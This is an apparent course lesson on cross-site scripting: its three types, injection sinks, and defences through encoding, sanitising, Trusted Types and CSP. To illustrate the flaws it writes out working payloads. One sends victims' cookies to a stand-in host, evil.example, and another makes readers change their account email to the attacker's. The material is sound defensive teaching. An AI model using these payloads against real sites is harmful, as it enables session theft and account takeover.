---
summary: Cross-site scripting (XSS) happens when attacker-controlled text is treated as code inside your page, so the attacker's script runs with your origin's full rights. You will learn the three forms of XSS — reflected, stored and DOM-based — how each reaches the page, and the layered defence of context-aware encoding, HTML sanitising, safe DOM APIs, Trusted Types and Content Security Policy.
difficulty: intermediate
minutes: 60
objectives:
  - Explain why injected script defeats the Same-Origin Policy and what an attacker can do with it
  - Distinguish reflected, stored and DOM-based XSS by where the payload lives and which code inserts it
  - Identify injection sinks and the output context (HTML text, attribute, URL, script) of a value
  - Apply the right defence for each context — encoding, sanitising, safe DOM APIs — and explain why one escape function is not enough
  - Explain how CSP and Trusted Types limit the damage when an encoding mistake slips through
---

## Introduction

A comments page takes what a user typed and shows it to everyone else. If one user types `Nice post!`, every visitor sees those words. If a user types `<script>steal()</script>` and the page inserts it into the HTML unchanged, every visitor's browser sees a `<script>` element — and runs it.

That is **cross-site scripting (XSS)**: a vulnerability where data an attacker controls ends up interpreted as code (HTML or JavaScript) in someone else's view of your site. The name is historical — early examples involved one site injecting script into another — and today it means any script injection into a web page.

XSS matters more than most bugs because of *where* the code runs. The browser decides what a script may do by its origin, and injected script has your origin. It can read the page and every same-origin API response, call your APIs with the user's cookies, read `localStorage`, change what the user sees (a fake login form on your real domain), and read any CSRF token. The [[b3-browser-security|Same-Origin Policy]] cannot help, because the attacker is already inside.

## Before you start

- [[b3-browser-security]] — the threat model and why code inside your origin is fully trusted.
- [[b3-dom-manipulation]] and [[b3-innerhtml-outerhtml]] — how `innerHTML` parses strings into elements, versus [[b3-textcontent-innertext|textContent]], which does not.
- [[b3-url-components]] — the parts of a URL (query, fragment), since many payloads arrive there.
- Content Security Policy is taught fully in [[b3-csp]]; this lesson uses it only as a layer.

## The intuition

Every time your code builds a page, it glues together two kinds of material: **code** that you wrote (tags, attributes, scripts) and **data** that came from somewhere else (a username, a search term). The browser receives one long string and has no idea which parts were which. It parses everything by the rules of HTML.

So the question for every piece of data is: *when the browser parses this, could it end the "data" part and start a "code" part?* In HTML text, the character `<` can start a tag. Inside a quoted attribute, `"` can end the attribute. Inside a `href`, `javascript:` turns a link into code. XSS is always data escaping from its slot because the code that inserted it did not neutralise the characters that are special in that particular slot.

This is the same bug as SQL injection: mixing trusted structure and untrusted values in one string without telling the parser which is which.

## The anatomy of an XSS bug

Every XSS needs two things:

- A **source**: where attacker-controlled data enters. URL query strings and fragments, form fields, database records written by other users, `postMessage` data, `document.referrer`, `window.name`, third-party API responses.
- A **sink**: a place where data is interpreted as code. Server templates that output raw HTML, `innerHTML`, `outerHTML`, `insertAdjacentHTML`, `document.write`, `eval`, `setTimeout(string)`, `new Function`, `element.setAttribute('onclick', …)`, `location = …`, `href`/`src` attributes.

The three classic types differ in where the payload lives between source and sink:

| Type | Payload stored? | Who inserts it into the page | Typical source |
|---|---|---|---|
| Reflected | No — in the request | Server, in the response to that request | Query string, form post |
| Stored | Yes — in your database | Server (or client), for every viewer | Comments, profiles, file names |
| DOM-based | No (usually) | Client-side JavaScript | `location.hash`, `postMessage`, `location.search` |

The categories overlap — a stored payload inserted by client-side rendering is both stored and DOM-based — but they describe different attack delivery and different places to look in code.

```mermaid title="Where the payload travels in each type"
flowchart LR
  A["Attacker"] -->|"crafted link"| V["Victim browser"]
  V -->|"request with payload"| S["Server"]
  S -->|"reflected in HTML"| V
  A -->|"submits comment"| DB[("Database")]
  DB -->|"stored payload rendered"| V
  V -->|"JS reads location.hash into innerHTML"| V
```

## Reflected XSS {#b3-xss-reflected}

**Reflected XSS** is when a server takes part of an incoming request — usually a query parameter — and includes it unescaped in the HTML of the response to *that same request*. The payload is not saved anywhere; it travels inside the URL, and is "reflected" back by the server.

A typical vulnerable endpoint is a search page that echoes the search term:

```js title="server.js (vulnerable)"
// Express-style handler: q goes straight into the HTML.
app.get('/search', (req, res) => {
  const q = req.query.q ?? '';
  res.send(`<h1>Results for ${q}</h1>`);
});
```

A normal request `/search?q=shoes` returns `<h1>Results for shoes</h1>`. Now the attacker builds a link:

```text
https://shop.example/search?q=<img src=x onerror="fetch('https://evil.example/c?'+document.cookie)">
```

(In a real link the payload is percent-encoded; the server decodes it before use.) The response contains a real `<img>` element. The image fails to load, the `onerror` handler runs, and the script — running as `https://shop.example` — sends the victim's readable cookies to the attacker. Note the payload did not need a `<script>` tag; event-handler attributes are the most common vector, partly because a `<script>` element inserted with `innerHTML` does not run, while `onerror` does.

**Delivery is the defining feature.** Because the payload lives in the URL, the attacker must get the victim to open that URL: a phishing email, a link on a forum, a hidden iframe or an automatic redirect from their own site. Each victim must be targeted. That makes reflected XSS somewhat less severe than stored XSS in practice, but it is still a full compromise of the session of whoever clicks. The link also *looks* trustworthy — it really is your domain — which is why it combines well with phishing and with [[b3-open-redirect|open redirects]].

**Where it hides:** search pages, error pages that echo the bad input ("Product `<x>` not found"), login pages that print the `username` back after a failed attempt, and any parameter copied into a hidden form field or a `<script>` block such as `var page = "{{ page }}";`.

**Why browsers used to stop some of this, and do not now.** Chrome, Safari and old Internet Explorer shipped "XSS auditors/filters" that tried to spot request parameters reappearing as script in the response. They missed many cases and could themselves be abused to disable legitimate scripts, so Chrome removed its XSS Auditor in Chrome 78 (2019) and the others followed. The `X-XSS-Protection` header that controlled them is obsolete; today's guidance is to omit it or send `X-XSS-Protection: 0`. Reflected XSS is your application's responsibility.

**The fix** is to encode the value for the context where it lands — HTML text here — so the browser sees characters, not markup. The full rules are in the XSS prevention section below; the short version is that `<img …>` must arrive as `&lt;img …&gt;`.

## Stored XSS {#b3-xss-stored}

**Stored XSS** (also called persistent XSS) is when the attacker's payload is saved by your application — in a database, a file, a cache — and later included in pages served to *other* users. The attacker submits it once; every viewer of the affected page runs it.

The classic example is a comment form. The attacker posts:

```html
Great article <img src=x onerror="fetch('/api/account/email',{method:'POST',
  headers:{'Content-Type':'application/json'},
  body:JSON.stringify({email:'attacker@evil.example'})})">
```

If the comments page renders the stored text as HTML, every logged-in reader silently changes their account email to the attacker's — after which a password reset hands the attacker the account. No link needs to be clicked; reading the page is enough.

That is why stored XSS is generally the most severe type:

- **No delivery step.** Victims arrive through normal use of the site.
- **Scale.** One payload can hit every visitor, including administrators. A payload in an admin-only view (a support ticket, a username shown in an admin table) targets exactly the most privileged users — sometimes called **blind XSS**, because the attacker never sees the page where it fires.
- **Self-propagation.** A payload that makes each victim post the payload again spreads like a worm. The 2005 Samy worm on MySpace reached over a million profiles in about a day this way.

**Where it hides** is anywhere user content is shown: profile names, bios, comments, chat messages, product reviews, uploaded file names, SVG uploads (SVG is XML that can contain `<script>`; serving user SVGs from your origin as `image/svg+xml` and opening them directly can run it), Markdown rendered to HTML, and data imported from third-party systems. A common modern variant is *stored data rendered by the client*: the API returns the raw comment, and the frontend inserts it with `innerHTML`. That is stored XSS delivered through a DOM sink.

**Encode on output, not on input.** A tempting fix is to strip `<` from comments when they are saved. It goes wrong in three ways: the same data is used in several contexts (HTML, JSON, a CSV export, an email) that need different escaping; filters written by hand miss variants; and you corrupt legitimate content (`a < b`). The robust rule is to store what the user typed and encode it at the moment it is placed into a specific output context. Input validation is still useful — a phone number field should contain digits — but as data quality, not as the XSS defence.

When users are *meant* to supply formatting — a rich-text editor, Markdown — encoding would destroy it, so you **sanitise** instead: parse the HTML and keep only an allow-list of harmless tags and attributes. That is covered under prevention.

## DOM-Based XSS {#b3-xss-dom-based}

**DOM-based XSS** happens entirely in client-side JavaScript: your own script reads attacker-controllable data from a browser API and writes it into a dangerous sink. The server may never see the payload, so server-side encoding and server logs do not help.

A minimal vulnerable page:

```html title="welcome.html (vulnerable)"
<div id="greeting"></div>
<script>
  // Reads the fragment: welcome.html#name=Ana
  const params = new URLSearchParams(location.hash.slice(1));
  const name = params.get('name') ?? 'guest';
  document.getElementById('greeting').innerHTML = `Hello, ${name}`;
</script>
```

The link `welcome.html#name=<img src=x onerror=alert(document.domain)>` makes `innerHTML` create a real `<img>` whose `onerror` runs. The fragment (everything after `#`) is **never sent to the server**, so a server-side firewall or template cannot see or block it. That is what makes DOM XSS hard to find from the backend.

The vocabulary for DOM XSS is **sources and sinks**:

| Common sources | Common sinks |
|---|---|
| `location.href`, `.search`, `.hash`, `.pathname` | `innerHTML`, `outerHTML`, `insertAdjacentHTML` |
| `document.referrer`, `window.name` | `document.write`, `document.writeln` |
| `postMessage` event `data` | `eval`, `new Function`, `setTimeout(string)` |
| `localStorage` / `sessionStorage` values (if attackers could write them) | `location = …`, `location.assign`, `a.href`, `iframe.src` |
| API responses containing user content | jQuery `$(html)`, `.html()`, framework escape hatches |

Two sinks deserve special mention because they do not look dangerous:

- **URL sinks.** `link.href = userUrl` or `location.href = params.get('next')` runs code when the URL is `javascript:alert(1)`. No HTML is parsed at all. The fix is to parse the URL with the [[b3-url-api|URL API]] and allow only `https:` (and perhaps `http:` or `mailto:`).
- **`postMessage` handlers.** A listener that does `el.innerHTML = event.data` without checking `event.origin` lets *any* page that can open or frame yours inject HTML. Check the origin ([[b3-postmessage-origin-check]]) and still treat the data as text.

**The fix is to choose a sink that cannot run code.** Instead of building HTML strings, build DOM nodes and set text:

```html title="welcome.html (fixed)"
<div id="greeting"></div>
<script>
  const params = new URLSearchParams(location.hash.slice(1));
  const name = params.get('name') ?? 'guest';
  // textContent never parses markup: "<img ...>" is shown as literal text.
  document.getElementById('greeting').textContent = `Hello, ${name}`;
</script>
```

`textContent`, `createElement`, `setAttribute` for non-URL, non-event attributes, and `classList` are safe sinks. Frameworks build on the same idea: React renders `{name}` as a text node, so DOM XSS in React apps comes almost entirely from `dangerouslySetInnerHTML`, `href={userUrl}` with a `javascript:` value (React has warned about these since 16.9 and React 19 blocks them by replacing the URL), and direct DOM access through refs.

DOM XSS is found by **taint tracing**: start at each sink in the codebase, follow the value back, and ask whether any source an attacker controls can reach it. Browser DevTools and tools such as DOM Invader in Burp Suite automate part of this. The structural cure, Trusted Types, makes the browser itself refuse strings at sinks — it is described below.

## XSS Prevention (encode, sanitize, CSP) {#b3-xss-prevention}

**XSS prevention** is a layered set of techniques: make untrusted data stay data in every place it is output (encoding), clean HTML you must accept (sanitising), avoid string-to-code sinks (safe APIs), and limit what an injected script could do if one slips through (CSP, Trusted Types, cookie flags). The first three prevent injection; the last group reduces damage.

### Layer 1: context-aware output encoding

**Output encoding** (often called escaping) replaces characters that are special in a context with a form the parser treats as literal. The crucial word is *context*: each place in a page has different special characters.

```js title="escape.js"
function escapeHtml(value) {
  return String(value)
    .replaceAll('&', '&amp;')
    .replaceAll('<', '&lt;')
    .replaceAll('>', '&gt;')
    .replaceAll('"', '&quot;')
    .replaceAll("'", '&#39;');
}

const query = '<img src=x onerror="alert(document.cookie)">';
console.log(`<p>Results for ${query}</p>`);
console.log(`<p>Results for ${escapeHtml(query)}</p>`);

// Escaping for HTML text does not make a value safe inside a URL attribute.
const link = 'javascript:alert(1)';
console.log(`<a href="${escapeHtml(link)}">profile</a>`);
```

```output
<p>Results for <img src=x onerror="alert(document.cookie)"></p>
<p>Results for &lt;img src=x onerror=&quot;alert(document.cookie)&quot;&gt;</p>
<a href="javascript:alert(1)">profile</a>
```

The second line is safe: the browser displays `<img …>` as text. `&` is replaced first so that the entities produced by the later replacements are not themselves re-escaped. Escaping both quote characters means the same function is safe for *quoted* attribute values too.

The third line shows the limit. The escaped `javascript:` URL contains no special HTML characters, so it passes through unchanged and is still executable when clicked. Each context needs its own rule:

| Output context | Example | What to do |
|---|---|---|
| HTML text | `<p>{v}</p>` | HTML-encode `& < > " '` |
| Quoted attribute | `<input value="{v}">` | HTML-encode, *always* quote the attribute |
| URL attribute | `<a href="{v}">` | Parse, allow only `https:`/`http:`/`mailto:`, then attribute-encode |
| Event-handler attribute | `onclick="f('{v}')"` | Do not do this — use `addEventListener` |
| Inside `<script>` | `var x = "{v}";` | Do not inline; put data in a `data-` attribute or JSON block and read it |
| CSS | `style="color: {v}"` | Allow-list values |

In practice you rarely write these functions. Server template engines (Jinja, Thymeleaf, EJS's `<%= %>`, Razor) and React, Vue and Angular encode HTML text and attributes **automatically**. Your job is to know their **escape hatches** — `{{ x | safe }}`, `<%- %>`, `th:utext`, `v-html`, `dangerouslySetInnerHTML`, Angular's `bypassSecurityTrustHtml` — and treat every use as a review point, plus to validate URLs yourself, because auto-escaping does not check schemes.

### Layer 2: sanitising HTML you have to accept

When users legitimately supply HTML (rich-text editors, Markdown rendered to HTML, email bodies), encoding would turn their formatting into visible tags. Instead you **sanitise**: parse the HTML into a tree, remove everything not on an allow-list (keep `<b>`, `<a href>` with safe schemes, drop `<script>`, `on*` attributes, `<iframe>`, `style` if not needed), and serialise the result.

Never write a sanitiser with regular expressions. HTML parsing has many quirks — malformed tags, mixed SVG and MathML namespaces, browsers "fixing" markup in ways that create new elements (**mutation XSS**) — and a mature library tracks them. On the client the standard choice is DOMPurify:

```js title="render-comment.js (fragment — DOMPurify loaded on the page)"
// Sanitise immediately before insertion, with the browser's own parser.
const clean = DOMPurify.sanitize(comment.html, {
  ALLOWED_TAGS: ['b', 'i', 'em', 'strong', 'a', 'p', 'ul', 'ol', 'li', 'code'],
  ALLOWED_ATTR: ['href'],
});
container.innerHTML = clean;
```

Sanitise as close to the sink as possible, with the same parser that will render it. Sanitising on the server and then letting the client modify the HTML again re-opens the door. Browsers are also standardising a built-in HTML Sanitizer API (`element.setHTML()`); support is still arriving across engines in 2025–2026, so check MDN before relying on it.

### Layer 3: safe sinks and Trusted Types

Prefer APIs that cannot interpret code: `textContent`, `createElement`, `setAttribute` for ordinary attributes, `addEventListener` instead of `on*` strings, and never `eval` or string arguments to `setTimeout`.

**Trusted Types** turn that preference into a rule the browser enforces. With the CSP directive `require-trusted-types-for 'script'`, dangerous sinks such as `innerHTML` and `script.src` throw a `TypeError` when given a plain string. They accept only `TrustedHTML` / `TrustedScriptURL` objects created by a **policy** you register, so all HTML creation goes through a few reviewed functions:

```js title="trusted-types.js (fragment — needs the CSP header to be enforced)"
const policy = trustedTypes.createPolicy('sanitize', {
  createHTML: (input) => DOMPurify.sanitize(input),
});
el.innerHTML = policy.createHTML(userHtml); // allowed
el.innerHTML = userHtml;                      // TypeError under the policy
```

Trusted Types have been supported in Chromium-based browsers since version 83; other engines have been adding support more recently, so check MDN for current status. In browsers without support the header is ignored, so it works as an extra layer, not the only one.

### Layer 4: Content Security Policy

A **Content Security Policy** ([[b3-csp]]) tells the browser which scripts may run. A strict policy such as

```text
Content-Security-Policy: script-src 'nonce-R4nd0m' 'strict-dynamic'; object-src 'none'; base-uri 'none'
```

means only `<script>` elements carrying that per-response nonce execute. Injected `<script>` tags and inline event handlers like `onerror="…"` are blocked because the attacker cannot know the nonce. CSP does not prevent the injection — the attacker's HTML is still in the page and can, for example, add fake content — but it stops most of the script execution that makes XSS dangerous. A policy containing `'unsafe-inline'` gives almost no XSS protection.

### Layer 5: limit the blast radius

- `HttpOnly` cookies cannot be read by `document.cookie`, so an injected script cannot copy the session cookie to another machine. It can still *use* the session from the victim's browser while the page is open.
- Keep secrets out of `localStorage` where any script can read them ([[b3-storage-security]]).
- Serve user uploads from a separate, cookie-less origin (for example `usercontent.example`) so script in an uploaded file runs in an origin that has nothing to steal.
- Require re-authentication for high-risk actions such as changing email or password.

## How it works internally

The reason context matters is the browser's parser. The HTML tokenizer is a state machine: in the *data* state a `<` switches to the *tag open* state; inside a double-quoted attribute value only `"` (and `&` for character references) is special; inside `<script>` the tokenizer looks only for `</script`. When encoding matches the parser state the value will be read in, no character can trigger a transition out of that state. When it does not match — HTML-encoding a value placed inside a JavaScript string, for example — some character the encoder ignored can still break out.

The second internal point is *when* code runs. Script elements created by the parser during page load run. A `<script>` inserted with `innerHTML` is marked "already started" and does not run — but `<img onerror>`, `<svg onload>`, `<iframe srcdoc>` and `javascript:` URLs do, which is why attackers prefer them and why "we strip `<script>`" is not a defence.

## Worked example: auditing a profile page

A profile page has three outputs: the display name in a heading, the website in a link, and a bio users write in Markdown.

1. **Display name** goes into HTML text. The template uses `{{ name }}` with auto-escaping: safe. A developer wants bold names and changes it to `{{ name | safe }}`: now stored XSS. Fix: keep escaping; style with CSS.
2. **Website link**: `<a href="{{ site }}">`. Auto-escaping encodes quotes, but `javascript:fetch(…)` passes. Fix: on save *and* on output, parse with `new URL()` and accept only `https:` and `http:` — and add `rel="noopener noreferrer"` since it is external.
3. **Bio**: Markdown is converted to HTML on the server and inserted raw. Markdown allows inline HTML in most libraries, so `<img onerror>` survives. Fix: disable raw HTML in the Markdown renderer *and* run the output through an allow-list sanitiser.
4. **Backstop**: add a nonce-based CSP and `HttpOnly` session cookie, roll out with Report-Only first.

## In real systems

Most production XSS today is found in escape hatches and in URL handling rather than in plain text output, because frameworks escape text by default. Large companies (Google, notably) moved whole codebases to safe-by-construction APIs plus Trusted Types and strict CSP and report large drops in XSS. Bug bounty programmes still pay most often for stored XSS in rich-content features and DOM XSS in client-side routing and `postMessage` handlers. Security scanners help, but only taint-aware review reliably finds DOM XSS.

## Trade-offs and alternatives

Encoding is cheap and exact but only works where you can identify the context. Sanitising preserves rich content but is complex and depends on a library staying current. CSP is powerful but takes effort to deploy without breaking inline scripts and third-party tags. Trusted Types give the strongest guarantee for DOM XSS but require refactoring every sink and currently protect only users of supporting browsers. The combination is what works: encoding/sanitising to prevent, CSP and Trusted Types to contain.

## Common mistakes

- **Sanitising on input and trusting the database.** Data used in several contexts needs context-specific encoding on output; input filters also miss data that arrived through imports or old bugs.
- **One escape function for everything.** HTML escaping does not protect URL, JavaScript or CSS contexts. Match the encoding to the sink.
- **Unquoted attributes.** In `<div title={v}>` a space ends the value; `x onmouseover=alert(1)` adds a new attribute without any `<` or `"`. Always quote.
- **Blocklisting `<script>`.** Payloads use event handlers, `javascript:` URLs, SVG and many encodings. Use allow-lists.
- **Trusting `HttpOnly` to stop XSS.** It only stops cookie *theft*; the attacker can still act as the user from inside the page.
- **Assuming fragments are safe because the server never sees them.** They are the main source for DOM XSS.

## Interview perspective

**"What are the types of XSS and how do they differ?"** Reflected: payload in the request, echoed by the server, needs a crafted link per victim. Stored: payload saved and served to every viewer, no click needed. DOM-based: client-side JS moves a source like `location.hash` into a sink like `innerHTML`; the server may never see it. Mention that the defence differs in *where* you fix it: server templates for the first two, client code for the third.

**"How do you prevent XSS in a React app?"** React escapes text children. Risks remain in `dangerouslySetInnerHTML` (sanitise with DOMPurify), user-controlled `href`/`src` (validate schemes), direct DOM work through refs, server-side rendering of state into `<script>` tags (serialise safely), and third-party scripts. Add strict CSP and `HttpOnly` cookies.

**"Does CSP prevent XSS?"** It mitigates it: the injection still happens, but a strict nonce- or hash-based policy blocks the injected script from executing. It is a second layer, and weak policies with `'unsafe-inline'` give little protection.

**Follow-up: "Why not escape on input?"** Because the correct encoding depends on the output context, which is unknown at input time, and because filtering corrupts legitimate data.

```quiz
Q: A page runs `document.getElementById('msg').innerHTML = location.hash.slice(1)`. Server logs show no suspicious requests. Which statement is right?
- [ ] There is no XSS risk because the server would log any payload
- [x] It is DOM-based XSS: the fragment never reaches the server, and `innerHTML` parses it as HTML
- [ ] It is safe because `<script>` tags inserted via `innerHTML` do not run
> The fragment after `#` is not sent in HTTP requests, so the server cannot see or block it.
> While inserted `<script>` elements indeed do not execute, payloads such as
> `<img src=x onerror=…>` do, so the page is vulnerable. Use `textContent` instead.
```

```quiz
Q: A template correctly HTML-encodes `{{ url }}` in `<a href="{{ url }}">`. A user sets their URL to `javascript:alert(1)`. What happens when someone clicks?
- [ ] Nothing, because the value was HTML-encoded
- [x] The script runs, because the value contains no characters HTML encoding changes
- [ ] The browser blocks all `javascript:` URLs in `href` by default
> HTML encoding only neutralises characters special to HTML. The `javascript:` scheme is
> dangerous in a URL context, so you must parse the URL and allow only safe schemes.
> Browsers still run `javascript:` links unless a CSP without `'unsafe-inline'` blocks them.
```

```quiz
Q: Why is stored XSS usually rated more severe than reflected XSS?
- [ ] Stored XSS can read HttpOnly cookies and reflected XSS cannot
- [ ] Stored XSS bypasses CSP and reflected XSS does not
- [x] It runs for every visitor of the affected page without any crafted link
> Both run with the same origin privileges, and the same CSP and HttpOnly rules apply to both.
> The difference is delivery: reflected XSS needs each victim to open a crafted URL, while a
> stored payload fires for everyone, including administrators, through normal browsing.
```

## Practice

1. Search a codebase you know for `innerHTML`, `dangerouslySetInnerHTML`, `v-html`, `document.write`, `eval(` and `href={`. For each hit, trace the value back to its source.
2. Extend `escapeHtml` into a `safeUrl(value)` function that returns the value only if `new URL(value, location.origin).protocol` is `https:` or `http:`, and `'#'` otherwise. Test it with `javascript:alert(1)`, ` JAVASCRIPT:alert(1)` (leading space, capitals) and `/profile`.
3. Write a strict CSP for a page with one inline bootstrap script, using a nonce. Which payloads from this lesson would it block?

## Quick revision {#quick-revision}

- XSS = untrusted data interpreted as HTML/JS in your page; runs with your origin's full rights; defeats SOP and CSRF tokens.
- Source → sink. Sinks: `innerHTML`, `outerHTML`, `insertAdjacentHTML`, `document.write`, `eval`, `setTimeout(string)`, URL sinks (`href`, `location`), framework escape hatches.
- Reflected: payload in request, echoed in response, needs a crafted link per victim. Browser XSS auditors were removed (Chrome 78); `X-XSS-Protection` is obsolete.
- Stored: payload saved, served to all viewers incl. admins; no click needed; can worm. Encode on output, not input.
- DOM-based: client JS moves `location.hash`/`search`, `postMessage`, `referrer` into a sink; fragment never reaches the server.
- `innerHTML`-inserted `<script>` does not run; `onerror`, `onload`, `javascript:` URLs do.
- Prevention: context-aware encoding (HTML text, quoted attribute, URL scheme check; never inline into JS/handlers) → sanitise with an allow-list library (DOMPurify) when HTML is required → safe sinks (`textContent`) → Trusted Types → strict nonce/hash CSP → `HttpOnly`, separate origin for uploads.

## Key takeaways {#key-takeaways}

- XSS is data crossing into code because it was inserted without the encoding its context requires.
- The three types differ in where the payload lives and who inserts it — the server for reflected and stored, client-side script for DOM-based — and so in where you look for the bug.
- Encoding depends on context: escaping HTML does nothing for `javascript:` URLs or values inside scripts.
- When HTML must be accepted, sanitise with a maintained allow-list library at the point of insertion, never with regular expressions.
- CSP and Trusted Types do not fix injection, but they stop most injected script from running, which turns many critical bugs into minor ones.
- Frameworks escape text by default; review every escape hatch and every user-controlled URL.
